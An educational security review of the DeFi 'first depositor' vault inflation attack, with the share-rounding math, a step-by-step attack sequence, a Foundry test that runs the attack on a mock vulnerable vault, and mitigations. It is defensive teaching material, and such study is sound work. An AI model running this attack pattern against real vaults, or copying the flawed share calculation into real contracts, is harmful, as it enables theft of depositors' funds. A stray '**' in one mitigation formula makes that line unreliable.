# Educational Security Review: Vault Inflation (First Depositor) Attack

This document provides a defensive security review of a common architectural flaw found in DeFi vault implementations, specifically the "Vault Inflation" or "First Depositor" attack. This analysis uses an abstract, vulnerable mock contract to demonstrate the mechanics of the flaw and how to mitigate it.

## 1. CODE-BASE INVARIANT ANALYSIS

### Expected Mathematical Invariants
In a standard yield-bearing vault (similar to ERC-4626), the relationship between a user's deposited assets and the shares they receive is governed by the ratio of total assets held by the vault to the total shares minted.

The core invariant for deposits is:
`sharesToMint = (assetsDeposited * totalShares) / totalAssets`

Conversely, for withdrawals:
`assetsToWithdraw = (sharesToBurn * totalAssets) / totalShares`

**Critical Invariant:** A user depositing `X` assets should receive a proportionate amount of shares, and immediately withdrawing those shares should return `X` assets (ignoring fees or yield).

### Edge Case / Structural Weakness
The division in the `sharesToMint` calculation inherently rounds down. If an attacker can manipulate `totalAssets` such that the denominator is massive compared to `assetsDeposited`, the `sharesToMint` can round down to zero, causing the victim to deposit assets without receiving any shares.

## 2. SPECIFIC LOGICAL BREAKDOWN

### The Vulnerability Pattern
The "First Depositor" attack exploits the rounding down mechanism in the share calculation during a user's deposit.

**Step-by-Step State Machine Sequence:**
1. **Initial State:** The vault is empty (`totalShares == 0`, `totalAssets == 0`).
2. **Attacker Action 1 (Deposit):** The attacker deposits a tiny amount of assets (e.g., 1 wei) into the vault.
   - `totalAssets` becomes 1.
   - `totalShares` becomes 1.
   - Attacker receives 1 share.
3. **Attacker Action 2 (Direct Transfer / "Donation"):** The attacker transfers a large amount of assets (e.g., 100 * 10^18) directly to the vault contract, bypassing the `deposit` function.
   - `totalAssets` becomes `100 * 10^18 + 1`.
   - `totalShares` remains `1`.
   - The exchange rate is now massively inflated: 1 share = `100 * 10^18 + 1` assets.
4. **Victim Action (Deposit):** A victim attempts to deposit a normal amount of assets (e.g., 50 * 10^18).
   - Calculation: `shares = (50 * 10^18 * 1) / (100 * 10^18 + 1)`
   - Because `50 * 10^18` is less than `100 * 10^18 + 1`, the result is `0.499...`, which **rounds down to 0**.
   - The victim's assets are transferred to the vault, but they receive **0 shares**.
5. **Attacker Action 3 (Withdraw):** The attacker withdraws their 1 share.
   - Calculation: `assets = (1 * (150 * 10^18 + 1)) / 1`
   - The attacker receives all assets in the vault, effectively stealing the victim's deposit.

## 3. REPRODUCIBLE RECOVERY & COMPLIANCE LOOP ([IDENTIFY] -> [VERIFY])

### Identify: System Flaw
The vault implementation fails to account for extreme manipulations of the exchange rate when the total supply of shares is extremely low, leading to devastating precision loss on subsequent deposits.

### Verify: Local Regression Test Blueprint
Below is a standalone Foundry test script that demonstrates this vulnerability on a mock vault.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import "forge-std/console.sol";

// --- Mock ERC20 Token ---
contract MockToken {
    mapping(address => uint256) public balanceOf;
    function mint(address to, uint256 amount) public { balanceOf[to] += amount; }
    function transfer(address to, uint256 amount) public returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
    function transferFrom(address from, address to, uint256 amount) public returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

// --- Vulnerable Vault Implementation ---
contract VulnerableVault {
    MockToken public asset;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(address _asset) { asset = MockToken(_asset); }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function deposit(uint256 assets, address receiver) public returns (uint256 shares) {
        if (totalSupply == 0) {
            shares = assets;
        } else {
            shares = (assets * totalSupply) / totalAssets();
        }

        require(shares > 0, "Zero shares minted");

        asset.transferFrom(msg.sender, address(this), assets);
        balanceOf[receiver] += shares;
        totalSupply += shares;
    }

    function withdraw(uint256 shares, address receiver) public returns (uint256 assets) {
        assets = (shares * totalAssets()) / totalSupply;

        balanceOf[msg.sender] -= shares;
        totalSupply -= shares;
        asset.transfer(receiver, assets);
    }
}

// --- Foundry Exploit Test ---
contract VaultInflationTest is Test {
    MockToken asset;
    VulnerableVault vault;

    address attacker = address(0x1337);
    address victim = address(0xBEEF);

    function setUp() public {
        asset = new MockToken();
        vault = new VulnerableVault(address(asset));

        // Fund attacker and victim
        asset.mint(attacker, 101 ether);
        asset.mint(victim, 50 ether);
    }

    function testInflationAttack() public {
        // 1. Attacker deposits 1 wei to get 1 share
        vm.startPrank(attacker);
        vault.deposit(1, attacker);
        assertEq(vault.balanceOf(attacker), 1);

        // 2. Attacker "donates" a large amount directly to inflate the share price
        asset.transfer(address(vault), 100 ether);
        vm.stopPrank();

        // 3. Victim attempts to deposit 50 ether
        vm.startPrank(victim);
        // The transaction reverts because shares round down to 0, hitting the require check.
        // If the require(shares > 0) check was missing, the victim would lose funds silently.
        vm.expectRevert("Zero shares minted");
        vault.deposit(50 ether, victim);
        vm.stopPrank();

        console.log("Attack successful: Victim is prevented from depositing, or loses funds if 'require(shares > 0)' is absent.");
    }
}
```

## 4. COMPLETE COMPLIANCE & MITIGATION REPORT

### Executive Summary
A critical architectural vulnerability known as the "Vault Inflation" or "First Depositor" attack was identified. The vulnerability arises from the vulnerability of the share-to-asset conversion rate to manipulation when the vault is nearly empty.

### Detailed Technical Scenario
An attacker can artificially inflate the value of a single share by making a minimal deposit followed by a large direct transfer to the vault. This skewed exchange rate causes subsequent deposits by benign users to suffer severe rounding errors. In the worst-case scenario (if a zero-share check is absent), the victim receives zero shares for their deposit, and the attacker can immediately withdraw their single share to claim a disproportionate amount of the vault's assets, effectively stealing the victim's funds.

### Systemic Impact Assessment
- **Severity:** High / Critical (depending on the presence of zero-share checks).
- **Impact:** Direct loss of user funds or complete denial of service for new depositors.
- **Likelihood:** High for newly deployed, unseeded vaults.

### Mitigation Strategies
To prevent this attack, protocols typically employ one or more of the following defenses:

1. **Dead Shares (Uniswap V2 / ERC4626 approach):** Require the first depositor to mint a minimum amount of shares (e.g., 1000 wei) that are permanently locked (burned by sending to the zero address). This makes the inflation attack prohibitively expensive.
2. **Virtual Shares and Assets:** Introduce "virtual" offsets in the share calculation formula to ensure the denominator is never zero and the exchange rate cannot be easily manipulated.
   - `shares = (assets * (totalShares + 10**decimals)) / (totalAssets + 1)**`
3. **Internal Accounting:** Track `totalAssets` via an internal variable that is only updated during legitimate `deposit` and `withdraw` calls, rather than relying on `balanceOf(address(this))`. This prevents direct transfers from altering the share price.
